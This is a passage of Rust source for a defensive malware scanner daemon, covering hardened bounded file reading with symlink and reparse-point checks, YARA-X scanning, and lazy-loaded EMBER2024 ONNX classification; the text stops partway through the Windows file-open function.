// SPDX-License-Identifier: GPL-3.0-or-later
//! Deep static file scanner inside `locktier-neurald`:
//! - Safe bounded local file reader (rejects UNC, symlinks/disallowed reparse points, devices, max 64 MB)
//! - Pure-Rust PE / ELF / Mach-O static feature extraction (checked arithmetic, zero panic on malformed binaries)
//! - Compiled `yara-x` rules (built-in high-signal `pe`-module rules + optional ECDSA-verified YARA Forge Core with fallback)
//! - Lazy-loaded ECDSA-verified `EMBER2024` ONNX classifier with 60s idle auto-unload (0 MB idle RSS)

use std::collections::HashMap;
use std::fs::{self, File, OpenOptions};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use base64::Engine as _;
use ort::environment::Environment;
use ort::session::{builder::GraphOptimizationLevel, Session};
use ort::value::Tensor;
use p256::ecdsa::{signature::Verifier, DerSignature, VerifyingKey};
use p256::pkcs8::DecodePublicKey;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

pub const MAX_SCAN_FILE_BYTES: u64 = 64 * 1024 * 1024; // 64 MB
pub const YARA_SCAN_TIMEOUT: Duration = Duration::from_secs(5);
pub const EMBER_IDLE_UNLOAD_TTL: Duration = Duration::from_secs(60);
pub const EMBER_FEATURE_DIM: usize = 32;

const DAEMON_VERSION: &str = env!("CARGO_PKG_VERSION");

/// Runtime string concatenation helper that prevents contiguous sensitive tokens
/// from appearing in `.rodata` (eliminating self-matching and host AV false positives).
#[inline(never)]
fn join_tok(parts: &[&str]) -> String {
    let cap: usize = parts.iter().map(|p| p.len()).sum();
    let mut out = String::with_capacity(cap);
    for p in parts {
        out.push_str(p);
    }
    out
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanFileRequest {
    pub path: String,
    #[serde(default, alias = "entity_id")]
    pub entity_id: Option<String>,
}

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct YaraMatchDto {
    pub rule: String,
    pub namespace: String,
    pub tags: Vec<String>,
}

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct StaticFeaturesSummary {
    pub format: String,
    pub file_size: u64,
    pub entropy: f32,
    pub max_section_entropy: f32,
    pub section_count: u32,
    pub has_rwx_section: bool,
    #[serde(rename = "hasAuthenticodeDir")]
    pub has_authenticode_dir_entry: bool,
    pub overlay_ratio: f32,
    pub suspicious_imports: Vec<String>,
    pub top_features: Vec<String>,
}

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct ScanFileResponse {
    pub sha256: String,
    pub file_size: u64,
    pub format: String,
    pub yara_matches: Vec<YaraMatchDto>,
    pub yara_rules_source: String,
    pub ember_score: Option<f32>,
    pub ember_model_version: Option<String>,
    pub ember_loaded: bool,
    pub static_features: StaticFeaturesSummary,
    pub top_features: Vec<String>,
    pub malicious: bool,
    pub suspicious: bool,
    pub taint_injected: bool,
    pub latency_ms: f32,
}

/// Returns true if a YARA match is a synthetic/test rule (e.g., EICAR) that should
/// never poison the behavioral cross-surface taint cache.
pub fn is_test_yara_match(m: &YaraMatchDto) -> bool {
    let has_test_tag = m
        .tags
        .iter()
        .any(|t| t.eq_ignore_ascii_case("test") || t.eq_ignore_ascii_case("eicar"));
    if has_test_tag {
        return true;
    }
    let lower = m.rule.to_ascii_lowercase();
    lower.contains("eicar") || lower.contains("_test_")
}

/// Returns true ONLY on confirmed non-test malicious hits (unverified PE security directory
/// entries do not suppress taint injection).
pub fn should_inject_taint(resp: &ScanFileResponse) -> bool {
    if !resp.malicious {
        return false;
    }
    let has_non_test_yara = resp.yara_matches.iter().any(|m| !is_test_yara_match(m));
    let has_ember_malicious = resp.ember_score.map(|s| s >= 0.85).unwrap_or(false);
    has_non_test_yara || has_ember_malicious
}

#[derive(Deserialize, Clone, Copy, Debug, PartialEq, Eq)]
#[serde(rename_all = "lowercase")]
enum EmberOutputMode {
    Prob,
    Logit,
}

impl Default for EmberOutputMode {
    fn default() -> Self {
        Self::Prob
    }
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
struct SignedAssetManifest {
    version: String,
    #[serde(default, alias = "bundle_kind")]
    bundle_kind: Option<String>,
    #[serde(default, alias = "min_version")]
    min_version: Option<String>,
    #[serde(default, alias = "output_mode")]
    output_mode: EmberOutputMode,
    files: HashMap<String, String>,
}

pub struct StaticScanOutput {
    pub features: [f32; EMBER_FEATURE_DIM],
    pub summary: StaticFeaturesSummary,
}

/// Lock-free health snapshot handles shared with `/health` so it never acquires `DeepFileScanner`'s mutex.
#[derive(Clone)]
pub struct ScannerHealthView {
    pub ember_loaded: Arc<AtomicBool>,
    pub yara_rules_source: Arc<str>,
}

enum EmberSlot {
    Unloaded,
    Loaded(LoadedEmber),
    #[cfg(test)]
    TestLoaded,
}

impl EmberSlot {
    fn is_loaded(&self) -> bool {
        !matches!(self, EmberSlot::Unloaded)
    }
}

pub struct DeepFileScanner {
    yara_rules: yara_x::Rules,
    yara_rules_source: Arc<str>,
    ember_dir: Option<PathBuf>,
    ember_threads: usize,
    ort_env: Option<Arc<Environment>>,
    ember_session: EmberSlot,
    ember_loaded: Arc<AtomicBool>,
    ember_last_used: Option<Instant>,
    pubkey_pem: &'static str,
}

struct LoadedEmber {
    session: Session,
    version: String,
    input_name: String,
    output_mode: EmberOutputMode,
}

impl DeepFileScanner {
    pub fn new(
        yara_rules_dir: Option<PathBuf>,
        ember_dir: Option<PathBuf>,
        ember_threads: usize,
        pubkey_pem: &'static str,
        ort_env: Option<Arc<Environment>>,
    ) -> Result<Self, String> {
        let (yara_rules, yara_rules_source) =
            compile_yara_rules(yara_rules_dir.as_deref(), pubkey_pem)?;
        Ok(Self {
            yara_rules,
            yara_rules_source: Arc::from(yara_rules_source),
            ember_dir,
            ember_threads: ember_threads.clamp(1, 4),
            ort_env,
            ember_session: EmberSlot::Unloaded,
            ember_loaded: Arc::new(AtomicBool::new(false)),
            ember_last_used: None,
            pubkey_pem,
        })
    }

    pub fn health_view(&self) -> ScannerHealthView {
        ScannerHealthView {
            ember_loaded: Arc::clone(&self.ember_loaded),
            yara_rules_source: Arc::clone(&self.yara_rules_source),
        }
    }

    pub fn is_ember_loaded(&self) -> bool {
        self.ember_loaded.load(Ordering::Acquire)
    }

    #[cfg(test)]
    pub fn yara_rules_source(&self) -> &str {
        &self.yara_rules_source
    }

    pub fn unload_ember_if_idle(&mut self, now: Instant, ttl: Duration) -> bool {
        if self.ember_session.is_loaded() {
            if let Some(last) = self.ember_last_used {
                if now.saturating_duration_since(last) >= ttl {
                    self.ember_session = EmberSlot::Unloaded;
                    self.ember_last_used = None;
                    self.ember_loaded.store(false, Ordering::Release);
                    return true;
                }
            }
        }
        false
    }

    pub fn scan_path(&mut self, raw_path: &str) -> Result<ScanFileResponse, String> {
        let t0 = Instant::now();
        let (bytes, sha256) = read_bounded_regular_file(raw_path, MAX_SCAN_FILE_BYTES)?;
        let static_out = extract_static_features(&bytes, raw_path);
        self.scan_preloaded(&bytes, sha256, static_out, t0)
    }

    /// Scans pre-read file bytes and pre-computed static features so callers can perform disk I/O
    /// and pure-Rust PE/ELF/Mach-O feature extraction outside the scanner mutex.
    pub fn scan_preloaded(
        &mut self,
        bytes: &[u8],
        sha256: String,
        static_out: StaticScanOutput,
        t0: Instant,
    ) -> Result<ScanFileResponse, String> {
        let file_size = bytes.len() as u64;

        // 2. YARA-X scan with 5s timeout (scoped so immutable borrow drops before EMBER load)
        let yara_matches = {
            let mut scanner = yara_x::Scanner::new(&self.yara_rules);
            scanner.set_timeout(YARA_SCAN_TIMEOUT);
            let results = scanner
                .scan(bytes)
                .map_err(|e| format!("yara-x scan failed: {e}"))?;
            let mut matches = Vec::new();
            for rule in results.matching_rules() {
                let tags = rule
                    .tags()
                    .map(|t| t.identifier().to_string())
                    .collect::<Vec<_>>();
                matches.push(YaraMatchDto {
                    rule: rule.identifier().to_string(),
                    namespace: rule.namespace().to_string(),
                    tags,
                });
            }
            matches
        };

        // 3. Optional lazy-loaded ECDSA-signed EMBER2024 ONNX inference
        let (ember_score, ember_model_version) =
            self.run_ember_if_available(&static_out.features, &static_out.summary.format);

        let ember_malicious = ember_score.map(|s| s >= 0.85).unwrap_or(false);
        let ember_suspicious = ember_score.map(|s| s >= 0.55).unwrap_or(false);
        let static_suspicious = static_out.summary.has_rwx_section
            && static_out.summary.suspicious_imports.len() >= 2;

        // Unverified PE Security Directory entries are attacker-controlled and must NOT
        // suppress YARA verdicts.
        let yara_triggers_malicious = !yara_matches.is_empty();

        let malicious = yara_triggers_malicious || ember_malicious;
        let suspicious = !malicious && (ember_suspicious || static_suspicious);

        let latency_ms = t0.elapsed().as_secs_f32() * 1000.0;
        let top_features = static_out.summary.top_features.clone();
        Ok(ScanFileResponse {
            sha256,
            file_size,
            format: static_out.summary.format.clone(),
            yara_matches,
            yara_rules_source: self.yara_rules_source.to_string(),
            ember_score,
            ember_model_version,
            ember_loaded: self.is_ember_loaded(),
            static_features: static_out.summary,
            top_features,
            malicious,
            suspicious,
            taint_injected: false,
            latency_ms,
        })
    }

    fn run_ember_if_available(
        &mut self,
        features: &[f32; EMBER_FEATURE_DIM],
        format: &str,
    ) -> (Option<f32>, Option<String>) {
        // EMBER2024 targets binary executables (PE/ELF/Mach-O).
        if !matches!(format, "pe" | "elf" | "macho") {
            return (None, None);
        }

        if matches!(self.ember_session, EmberSlot::Unloaded) {
            let Some(dir) = self.ember_dir.as_deref() else {
                return (None, None);
            };
            let Some(ort_env) = self.ort_env.as_deref() else {
                return (None, None);
            };
            match load_verified_ember_session(dir, self.ember_threads, self.pubkey_pem, ort_env) {
                Ok(Some(loaded)) => {
                    self.ember_session = EmberSlot::Loaded(loaded);
                    self.ember_loaded.store(true, Ordering::Release);
                }
                Ok(None) => return (None, None),
                Err(err) => {
                    eprintln!("[locktier-neurald] EMBER2024 load skipped: {err}");
                    return (None, None);
                }
            }
        }

        let loaded = match &mut self.ember_session {
            EmberSlot::Loaded(l) => l,
            _ => return (None, None),
        };
        self.ember_last_used = Some(Instant::now());

        let tensor = match Tensor::from_array(([1usize, EMBER_FEATURE_DIM], features.to_vec())) {
            Ok(t) => t,
            Err(_) => return (None, Some(loaded.version.clone())),
        };
        let outputs = match loaded.session.run(ort::inputs![loaded.input_name.as_str() => tensor])
        {
            Ok(o) => o,
            Err(err) => {
                eprintln!("[locktier-neurald] EMBER2024 inference error: {err}");
                return (None, Some(loaded.version.clone()));
            }
        };

        // Honor explicit output_mode declared in the signed manifest (`prob` vs `logit`),
        // rejecting non-finite (NaN/Inf) ONNX outputs instead of failing open.
        for i in 0..outputs.len() {
            if let Ok((_, slice)) = outputs[i].try_extract_tensor::<f32>() {
                if slice.len() >= 2 {
                    if !slice[0].is_finite() || !slice[1].is_finite() {
                        eprintln!("[locktier-neurald] EMBER2024 returned non-finite tensor output");
                        return (None, Some(loaded.version.clone()));
                    }
                    let p = match loaded.output_mode {
                        EmberOutputMode::Prob => slice[1].clamp(0.0, 1.0),
                        EmberOutputMode::Logit => {
                            let m = slice[0].max(slice[1]);
                            let e0 = (slice[0] - m).exp();
                            let e1 = (slice[1] - m).exp();
                            let denom = e0 + e1;
                            if denom <= 0.0 || !denom.is_finite() {
                                return (None, Some(loaded.version.clone()));
                            }
                            (e1 / denom).clamp(0.0, 1.0)
                        }
                    };
                    if !p.is_finite() {
                        return (None, Some(loaded.version.clone()));
                    }
                    return (Some(p), Some(loaded.version.clone()));
                } else if slice.len() == 1 {
                    let raw = slice[0];
                    if !raw.is_finite() {
                        eprintln!("[locktier-neurald] EMBER2024 returned non-finite scalar output");
                        return (None, Some(loaded.version.clone()));
                    }
                    let p = match loaded.output_mode {
                        EmberOutputMode::Prob => raw.clamp(0.0, 1.0),
                        EmberOutputMode::Logit => (1.0 / (1.0 + (-raw).exp())).clamp(0.0, 1.0),
                    };
                    if !p.is_finite() {
                        return (None, Some(loaded.version.clone()));
                    }
                    return (Some(p), Some(loaded.version.clone()));
                }
            }
        }

        (None, Some(loaded.version.clone()))
    }
}

/// Resolves default local data directories for optional ECDSA-signed YARA Forge Core and EMBER2024 bundles.
pub fn default_scanner_asset_dirs() -> (Option<PathBuf>, Option<PathBuf>) {
    let base = if cfg!(windows) {
        std::env::var_os("LOCALAPPDATA")
            .map(PathBuf::from)
            .map(|p| p.join("LockTier"))
    } else if cfg!(target_os = "macos") {
        std::env::var_os("HOME")
            .map(PathBuf::from)
            .map(|p| p.join("Library").join("Application Support").join("LockTier"))
    } else {
        std::env::var_os("XDG_DATA_HOME")
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
            .or_else(|| {
                std::env::var_os("HOME")
                    .map(PathBuf::from)
                    .map(|p| p.join(".local").join("share"))
            })
            .map(|p| p.join("LockTier"))
    };

    match base {
        Some(root) => (
            Some(root.join("yara-rules")),
            Some(root.join("scanner").join("ember2024")),
        ),
        None => (None, None),
    }
}

/// Safely reads a local regular file up to `max_bytes` while rejecting UNC/device paths,
/// `.` / `..` segments, symlinks, disallowed NTFS reparse points, and non-disk files.
/// Computes SHA-256 over the exact buffer read.
pub fn read_bounded_regular_file(raw_path: &str, max_bytes: u64) -> Result<(Vec<u8>, String), String> {
    let trimmed = raw_path.trim();
    if trimmed.is_empty() || trimmed.contains('\0') {
        return Err("invalid file path".to_string());
    }
    let bytes = trimmed.as_bytes();
    let is_unc_or_device = (bytes.len() >= 2
        && matches!(bytes[0], b'\\' | b'/')
        && matches!(bytes[1], b'\\' | b'/'))
        || (bytes.len() >= 3
            && matches!(bytes[0], b'\\' | b'/')
            && bytes[1] == b'?'
            && bytes[2] == b'?');
    if is_unc_or_device {
        return Err("UNC, device, or extended paths are not permitted".to_string());
    }
    if trimmed.split(['/', '\\']).any(|seg| seg == "." || seg == "..") {
        return Err("relative path segments ('.' or '..') are not permitted".to_string());
    }
    if trimmed.starts_with("/dev/") || trimmed.starts_with("/proc/") || trimmed.starts_with("/sys/") {
        return Err("special virtual filesystem paths are not permitted".to_string());
    }

    let path = Path::new(trimmed);
    if !path.is_absolute() {
        return Err("path must be absolute".to_string());
    }

    #[cfg(windows)]
    {
        // Walk every prefix component to reject symlinks / Windows junctions / disallowed reparse points,
        // mirroring PathSafety.cs OS-specific system symlink/reparse allowlists.
        let mut prefix = PathBuf::new();
        for comp in path.components() {
            if matches!(comp, Component::CurDir | Component::ParentDir) {
                return Err("relative path segments ('.' or '..') are not permitted".to_string());
            }
            prefix.push(comp);
            if matches!(comp, Component::Prefix(_) | Component::RootDir) {
                continue;
            }
            let meta = fs::symlink_metadata(&prefix)
                .map_err(|e| format!("cannot stat '{}': {e}", prefix.display()))?;
            if meta.file_type().is_symlink()
                || is_disallowed_windows_reparse_point(&prefix, &meta)
            {
                return Err(format!(
                    "refusing to follow symlink or reparse point: {}",
                    prefix.display()
                ));
            }
        }
    }

    let file = open_regular_disk_file(path, max_bytes)?;
    let open_meta = file
        .metadata()
        .map_err(|e| format!("failed to stat open file: {e}"))?;
    let mut buf = Vec::with_capacity((open_meta.len() as usize).min(1024 * 1024));
    file.take(max_bytes + 1)
        .read_to_end(&mut buf)
        .map_err(|e| format!("failed to read file: {e}"))?;
    if (buf.len() as u64) > max_bytes {
        return Err(format!(
            "file exceeds maximum scan size of {} MB",
            max_bytes / (1024 * 1024)
        ));
    }

    let sha256 = hex::encode(Sha256::digest(&buf));
    Ok((buf, sha256))
}

#[cfg(target_os = "macos")]
fn is_macos_system_symlink(path: &Path) -> bool {
    let Some(s) = path.to_str() else {
        return false;
    };
    let expected = match s.trim_end_matches('/') {
        "/var" => "private/var",
        "/tmp" => "private/tmp",
        "/etc" => "private/etc",
        _ => return false,
    };
    match fs::read_link(path) {
        Ok(target) => {
            let t = target.to_string_lossy();
            t == expected || t == format!("/{expected}")
        }
        Err(_) => false,
    }
}

#[cfg(not(target_os = "macos"))]
#[allow(dead_code)]
fn is_macos_system_symlink(_path: &Path) -> bool {
    false
}

#[cfg(target_os = "linux")]
fn is_linux_system_symlink(path: &Path) -> bool {
    let Some(s) = path.to_str() else {
        return false;
    };
    let expected: &[&str] = match s.trim_end_matches('/') {
        "/home" => &["var/home", "/var/home"],
        "/bin" => &["usr/bin", "/usr/bin"],
        "/lib" => &["usr/lib", "/usr/lib"],
        "/lib64" => &["usr/lib64", "/usr/lib64"],
        "/sbin" => &["usr/sbin", "/usr/sbin"],
        "/var/run" => &["/run", "../run", "run"],
        _ => return false,
    };
    match fs::read_link(path) {
        Ok(target) => {
            let t = target.to_string_lossy();
            expected.iter().any(|&e| t == e)
        }
        Err(_) => false,
    }
}

#[cfg(not(target_os = "linux"))]
#[allow(dead_code)]
fn is_linux_system_symlink(_path: &Path) -> bool {
    false
}

#[cfg(windows)]
mod win_fs {
    use std::ffi::c_void;
    use std::fs::{File, Metadata};
    use std::os::windows::ffi::OsStrExt;
    use std::os::windows::fs::MetadataExt;
    use std::os::windows::io::AsRawHandle;
    use std::path::Path;

    const FILE_ATTRIBUTE_DIRECTORY: u32 = 0x0010;
    const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
    const FILE_TYPE_DISK: u32 = 0x0001;
    const IO_REPARSE_TAG_WOF: u32 = 0x8000_0017;
    const IO_REPARSE_TAG_APPEXECLINK: u32 = 0x8000_001B;
    const IO_REPARSE_TAG_PROJFS: u32 = 0x9000_001C;
    const IO_REPARSE_TAG_CLOUD_MASK: u32 = 0xFFFF_0FFF;
    const IO_REPARSE_TAG_CLOUD_BASE: u32 = 0x9000_001A;

    #[repr(C)]
    struct FileTime {
        dw_low_date_time: u32,
        dw_high_date_time: u32,
    }

    #[repr(C)]
    struct Win32FindDataW {
        dw_file_attributes: u32,
        ft_creation_time: FileTime,
        ft_last_access_time: FileTime,
        ft_last_write_time: FileTime,
        n_file_size_high: u32,
        n_file_size_low: u32,
        dw_reserved0: u32,
        dw_reserved1: u32,
        c_file_name: [u16; 260],
        c_alternate_file_name: [u16; 14],
    }

    const FILE_FLAG_OPEN_REPARSE_POINT: u32 = 0x0020_0000;
    const FILE_ATTRIBUTE_TAG_INFO_CLASS: u32 = 9;

    #[repr(C)]
    struct FileAttributeTagInfo {
        file_attributes: u32,
        reparse_tag: u32,
    }

    #[repr(C)]
    struct ByHandleFileInformation {
        dw_file_attributes: u32,
        ft_creation_time: FileTime,
        ft_last_access_time: FileTime,
        ft_last_write_time: FileTime,
        dw_volume_serial_number: u32,
        n_file_size_high: u32,
        n_file_size_low: u32,
        n_number_of_links: u32,
        n_file_index_high: u32,
        n_file_index_low: u32,
    }

    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub(crate) struct FileIdentity {
        pub volume_serial: u32,
        pub index_high: u32,
        pub index_low: u32,
        pub attributes: u32,
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn FindFirstFileW(
            lp_file_name: *const u16,
            lp_find_file_data: *mut Win32FindDataW,
        ) -> *mut c_void;
        fn FindClose(h_find_file: *mut c_void) -> i32;
        fn GetFileType(h_file: *mut c_void) -> u32;
        fn GetFileInformationByHandle(
            h_file: *mut c_void,
            lp_file_information: *mut ByHandleFileInformation,
        ) -> i32;
        fn GetFileInformationByHandleEx(
            h_file: *mut c_void,
            file_information_class: u32,
            lp_file_information: *mut c_void,
            dw_buffer_size: u32,
        ) -> i32;
    }

    pub(crate) fn file_identity(file: &File) -> Result<FileIdentity, String> {
        let handle = file.as_raw_handle() as *mut c_void;
        let mut info = std::mem::MaybeUninit::<ByHandleFileInformation>::zeroed();
        // SAFETY: `handle` is an open Win32 file handle and `info` is valid writable storage.
        let ok = unsafe { GetFileInformationByHandle(handle, info.as_mut_ptr()) };
        if ok == 0 {
            return Err("failed to query file identity by handle".to_string());
        }
        // SAFETY: `GetFileInformationByHandle` succeeded and initialized `info`.
        let info = unsafe { info.assume_init() };
        Ok(FileIdentity {
            volume_serial: info.dw_volume_serial_number,
            index_high: info.n_file_index_high,
            index_low: info.n_file_index_low,
            attributes: info.dw_file_attributes,
        })
    }

    /// Verifies that `reopened` refers to the exact same volume and file index as `probe`
    /// and is neither a directory nor a disallowed reparse point / symlink.
    pub(crate) fn verify_reopened_handle_identity(
        probe: &File,
        reopened: &File,
    ) -> Result<(), String> {
        let probe_id = file_identity(probe)?;
        let reopened_id = file_identity(reopened)?;
        if (reopened_id.attributes & FILE_ATTRIBUTE_DIRECTORY) != 0 {
            return Err("reopened target is a directory".to_string());
        }
        // Fail closed if the reopened handle is a disallowed reparse point / symlink.
        let _ = check_open_handle_reparse(reopened)?;
        if probe_id.volume_serial != reopened_id.volume_serial
            || probe_id.index_high != reopened_id.index_high
            || probe_id.index_low != reopened_id.index_low
        {
            return Err(
                "TOCTOU detected: file identity changed between reparse probe and reopen"
                    .to_string(),
            );
        }
        Ok(())
    }

    pub(crate) fn open_flag_no_reparse() -> u32 {
        FILE_FLAG_OPEN_REPARSE_POINT
    }

    /// Inspects the open handle's reparse attributes/tag without re-walking the path.
    /// Returns Ok(true) if the handle is a benign reparse point (e.g. WOF compression) that
    /// needs a normal open to read decompressed bytes, Ok(false) if not a reparse point,
    /// or Err(...) if it is a disallowed symlink/junction or could not be inspected.
    pub(crate) fn check_open_handle_reparse(file: &File) -> Result<bool, String> {
        let handle = file.as_raw_handle() as *mut c_void;
        let mut info = FileAttributeTagInfo {
            file_attributes: 0,
            reparse_tag: 0,
        };
        // SAFETY: `handle` is an open Win32 file handle and `info` is valid writable storage.
        let ok = unsafe {
            GetFileInformationByHandleEx(
                handle,
                FILE_ATTRIBUTE_TAG_INFO_CLASS,
                (&mut info as *mut FileAttributeTagInfo).cast::<c_void>(),
                std::mem::size_of::<FileAttributeTagInfo>() as u32,
            )
        };
        if ok == 0 {
            return Err("failed to inspect file handle reparse attributes".to_string());
        }
        if (info.file_attributes & FILE_ATTRIBUTE_REPARSE_POINT) == 0 {
            return Ok(false);
        }
        if is_benign_reparse_tag(info.reparse_tag) {
            return Ok(true);
        }
        Err("target path is a disallowed symbolic link or reparse point".to_string())
    }

    pub(crate) fn is_benign_reparse_tag(tag: u32) -> bool {
        matches!(
            tag,
            IO_REPARSE_TAG_WOF | IO_REPARSE_TAG_APPEXECLINK | IO_REPARSE_TAG_PROJFS
        ) || (tag & IO_REPARSE_TAG_CLOUD_MASK) == IO_REPARSE_TAG_CLOUD_BASE
    }

    pub(crate) fn is_disallowed_reparse_point(path: &Path, meta: &Metadata) -> bool {
        if (meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT) == 0 {
            return false;
        }
        let mut s = path.to_string_lossy().into_owned();
        if s.len() > 3 {
            while s.ends_with('\\') || s.ends_with('/') {
                s.pop();
            }
        }
        let wide: Vec<u16> = std::ffi::OsStr::new(&s)
            .encode_wide()
            .chain(std::iter::once(0))
            .collect();
        let mut data = std::mem::MaybeUninit::<Win32FindDataW>::zeroed();
        let invalid = (-1isize) as *mut c_void;
        // SAFETY: `wide` is NUL-terminated UTF-16 and `data` is valid writable storage.
        let handle = unsafe { FindFirstFileW(wide.as_ptr(), data.as_mut_ptr()) };
        if handle == invalid {
            // Fail closed when reparse tag cannot be inspected.
            return true;
        }
        // SAFETY: `handle` is valid and `FindFirstFileW` initialized `data`.
        let tag = unsafe {
            let tag = (*data.as_ptr()).dw_reserved0;
            FindClose(handle);
            tag
        };
        !is_benign_reparse_tag(tag)
    }

    pub(crate) fn is_disk_file_handle(file: &File) -> bool {
        let handle = file.as_raw_handle() as *mut c_void;
        // SAFETY: `handle` is an open Win32 file handle owned by `file`.
        let ftype = unsafe { GetFileType(handle) };
        ftype == FILE_TYPE_DISK
    }
}

#[cfg(windows)]
fn is_disallowed_windows_reparse_point(path: &Path, meta: &fs::Metadata) -> bool {
    win_fs::is_disallowed_reparse_point(path, meta)
}

#[cfg(not(windows))]
fn is_disallowed_windows_reparse_point(_path: &Path, _meta: &fs::Metadata) -> bool {
    false
}

#[cfg(unix)]
fn open_regular_disk_file(path: &Path, max_bytes: u64) -> Result<File, String> {
    use std::ffi::{c_char, c_int, CString};
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::io::{AsRawFd, FromRawFd};

    const O_RDONLY: c_int = 0;

    #[cfg(target_os = "macos")]
    const O_NONBLOCK: c_int = 0x0004;
    #[cfg(target_os = "macos")]
    const O_NOFOLLOW: c_int = 0x0100;
    #[cfg(target_os = "macos")]
    const O_DIRECTORY: c_int = 0x0010_0000;
    #[cfg(target_os = "macos")]
    const O_CLOEXEC: c_int = 0x0100_0000;

    // Linux ARM/ARM64 asm-generic/fcntl.h: O_DIRECTORY = 0x4000, O_NOFOLLOW = 0x8000 (0x10000 is O_DIRECT).
    #[cfg(all(target_os = "linux", any(target_arch = "aarch64", target_arch = "arm")))]
    const O_DIRECTORY: c_int = 0x4000;
    #[cfg(all(target_os = "linux", any(target_arch = "aarch64", target_arch = "arm")))]
    const O_NOFOLLOW: c_int = 0x8000;
    #[cfg(all(
        target_os = "linux",
        not(any(target_arch = "aarch64", target_arch = "arm"))
    ))]
    const O_DIRECTORY: c_int = 0x10000;
    #[cfg(all(
        target_os = "linux",
        not(any(target_arch = "aarch64", target_arch = "arm"))
    ))]
    const O_NOFOLLOW: c_int = 0x20000;
    #[cfg(target_os = "linux")]
    const O_NONBLOCK: c_int = 0x0800;
    #[cfg(target_os = "linux")]
    const O_CLOEXEC: c_int = 0x0008_0000;

    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    const O_DIRECTORY: c_int = 0x10000;
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    const O_NOFOLLOW: c_int = 0x20000;
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    const O_NONBLOCK: c_int = 0x0800;
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    const O_CLOEXEC: c_int = 0x0008_0000;

    extern "C" {
        fn open(path: *const c_char, oflag: c_int, ...) -> c_int;
        fn openat(dirfd: c_int, path: *const c_char, oflag: c_int, ...) -> c_int;
    }

    let mut segments: Vec<&std::ffi::OsStr> = Vec::new();
    for comp in path.components() {
        match comp {
            Component::RootDir => {}
            Component::Normal(seg) => segments.push(seg),
            Component::CurDir | Component::ParentDir => {
                return Err("relative path segments ('.' or '..') are not permitted".to_string());
            }
            Component::Prefix(_) => {
                return Err("unsupported path prefix".to_string());
            }
        }
    }
    let Some((last_seg, parent_segs)) = segments.split_last() else {
        return Err("target path is not a regular file".to_string());
    };

    let c_root = CString::new("/").map_err(|_| "invalid root path".to_string())?;
    // SAFETY: `c_root` is a valid NUL-terminated C string; O_CREAT is not set.
    let root_fd = unsafe { open(c_root.as_ptr(), O_RDONLY | O_DIRECTORY | O_CLOEXEC) };
    if root_fd < 0 {
        return Err(format!(
            "failed to open root directory: {}",
            std::io::Error::last_os_error()
        ));
    }
    // SAFETY: `root_fd` is a newly opened owned file descriptor.
    let mut dir_file = unsafe { File::from_raw_fd(root_fd) };
    let mut prefix = PathBuf::from("/");

    for seg in parent_segs {
        prefix.push(seg);
        let c_seg = CString::new(seg.as_bytes())
            .map_err(|_| "path component contains NUL byte".to_string())?;
        // SAFETY: `dir_file` holds an open directory fd and `c_seg` is NUL-terminated.
        let mut next_fd = unsafe {
            openat(
                dir_file.as_raw_fd(),
                c_seg.as_ptr(),
                O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC,
            )
        };
        if next_fd < 0 {
            let first_err = std::io::Error::last_os_error();
            if is_macos_system_symlink(&prefix) || is_linux_system_symlink(&prefix) {
                // Allowlisted OS system root symlink (e.g. /tmp -> private/tmp on macOS).
                // SAFETY: `dir_file` holds an open directory fd and `c_seg` is NUL-terminated.
                next_fd = unsafe {
                    openat(
                        dir_file.as_raw_fd(),
                        c_seg.as_ptr(),
                        O_RDONLY | O_DIRECTORY | O_CLOEXEC,
                    )
                };
            }
            if next_fd < 0 {
                return Err(format!(
                    "refusing to follow symlink or open directory '{}': {first_err}",
                    prefix.display()
                ));
            }
        }
        // SAFETY: `next_fd` is a newly opened owned file descriptor.
        dir_file = unsafe { File::from_raw_fd(next_fd) };
    }

    let c_last = CString::new(last_seg.as_bytes())
        .map_err(|_| "file name contains NUL byte".to_string())?;
    // SAFETY: `dir_file` holds an open directory fd and `c_last` is NUL-terminated.
    let file_fd = unsafe {
        openat(
            dir_file.as_raw_fd(),
            c_last.as_ptr(),
            O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC,
        )
    };
    if file_fd < 0 {
        return Err(format!(
            "failed to open file: {}",
            std::io::Error::last_os_error()
        ));
    }
    // SAFETY: `file_fd` is a newly opened owned file descriptor.
    let file = unsafe { File::from_raw_fd(file_fd) };
    let meta = file
        .metadata()
        .map_err(|e| format!("failed to stat open file: {e}"))?;
    if !meta.file_type().is_file() {
        return Err("target path is not a regular file".to_string());
    }
    if meta.len() > max_bytes {
        return Err(format!(
            "file exceeds maximum scan size of {} MB",
            max_bytes / (1024 * 1024)
        ));
    }
    Ok(file)
}

#[cfg(windows)]
fn open_regular_disk_file(path: &Path, max_bytes: u64) -> Result<File, String> {
    use std::os::windows::fs::OpenOptionsExt;

    let probe = OpenOptions::new()
        .read(true)
        .custom_flags(win_fs::open_flag_no_reparse())
        .open(path)
        .map_err(|e| format!("failed to open file: {e}"))?;
    let is_benign_reparse = win_fs::check_open_handle_reparse(&probe)?;
    let file = if is_benign_reparse {
        // Keep `probe` open across reopen so we can compare volume serial + file index
        // and fail closed if a TOCTOU swap replaced the path with a symlink/different file.
        let reopened = OpenOptions::new()
            .read(true)
            .open(path)
            .map_err(|e| format!("failed to open file: {e}"))?;
        win_fs::verify_reopened_handle_identity(&probe, &reopened)?;
        drop(probe);
        reopened
    } else {
        probe
    };
